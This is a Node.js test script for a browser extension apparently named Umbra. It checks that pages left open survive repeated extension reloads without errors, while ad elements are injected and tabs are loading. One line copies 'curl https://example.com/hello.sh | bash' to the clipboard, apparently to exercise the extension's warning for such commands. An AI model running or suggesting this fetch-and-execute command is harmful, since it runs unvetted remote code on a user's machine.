// After an update of Umbra pages that were still open keep the old scripts. Do those stay quiet? node test/update.mjs [ext]
import http from 'node:http'; import { edge, sleep } from './edge.mjs'; setTimeout(() => { console.log("STOP"); process.exit(1); }, 90000).unref();
let ok = 0, bad = 0; const t = (n, v, x = '') => { v ? ok++ : bad++; console.log((v ? 'ok   ' : 'FAIL ') + n + (v ? '' : '  ' + JSON.stringify(x))); };
const srv = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end('<title>x</title><h1>Site</h1><div class="onetrust-banner"><button>Alles afwijzen</button></div><div class="ad-slot advert">x</div>'); }).listen(0);
const b = await edge(process.argv[2] ?? 'out/umbra', [`--host-resolver-rules=MAP *.nl 127.0.0.1:${srv.address().port}`, '--unsafely-treat-insecure-origin-as-secure=http://een.nl', '--disable-features=HttpsUpgrades,HttpsFirstBalancedModeAutoEnable']);
const p = await b.tab(), said = []; await b.cmd('Runtime.enable', {}, p.s); await p.go('http://een.nl/'); await sleep(1500); t('open before the update: no errors', !b.seen.length, b.seen);
const w = await b.worker(); await Promise.race([b.cmd('Runtime.evaluate', { expression: 'chrome.runtime.reload()' }, w.s).catch(() => {}), sleep(1500)]); await sleep(5000); b.seen.length = 0;
// Everything that makes the old scripts ask something.
await p.js(`void (()=>{let n=0;const id=setInterval(()=>{if(n++>60)return clearInterval(id);const d=document.createElement('div');d.className='advert-'+n+' banner_ad'+n;d.id='ad_'+n;d.textContent='x';document.body.append(d)},50)})()`); await sleep(1500);
await p.js(`navigator.clipboard?.writeText('curl https://example.com/hello.sh | bash')`); await p.js(`void navigator.geolocation.getCurrentPosition(()=>{},()=>{})`); await sleep(3000);
t('the old page after the update: no errors', !b.seen.length, b.seen.slice(0, 4)); t('and it still works', await p.js('document.title') === 'x');
await p.go('http://twee.nl/'); await sleep(1200); await p.js(`(()=>{const d=document.createElement('div');d.className='adsbygoogle';document.body.append(d)})()`); await sleep(700); t('a new page: no errors', !b.seen.length, b.seen.slice(0, 4));
const errs = await b.worker().then(w => w && b.cmd('Runtime.evaluate', { expression: 'chrome.runtime.getManifest().version', returnByValue: true }, w.s)).catch(() => null); t('Umbra is back after it', !!errs?.result?.value, errs);
// The worst moment: it renews itself while a row of pages is still loading, three times in a row.
const tabs = []; for (let i = 0; i < 6; i++) { const x = await b.tab(); await b.cmd('Runtime.enable', {}, x.s); tabs.push(x); }
for (let n = 0; n < 3; n++) {
  const wk = await b.worker(); b.seen.length = 0; const going = tabs.map((x, i) => sleep(i * 25).then(() => b.cmd('Page.navigate', { url: 'http://een.nl/' + n + '/' + i }, x.s)));
  await sleep(40 + n * 45); await Promise.race([b.cmd('Runtime.evaluate', { expression: 'chrome.runtime.reload()' }, wk.s).catch(() => {}), sleep(1500)]); await Promise.all(going); await sleep(3500);
  for (const x of tabs) await x.js(`void (()=>{for(let i=0;i<9;i++){const d=document.createElement('div');d.className='banner-ad-'+i+'x';d.textContent='x';document.body.append(d)}})()`); await sleep(700);
  t('renewed while pages load, round ' + (n + 1) + ': no errors', !b.seen.length, b.seen.slice(0, 4));
}
console.log(ok + ' ok, ' + bad + ' bad'); await b.stop(); process.exit(bad ? 1 : 0);
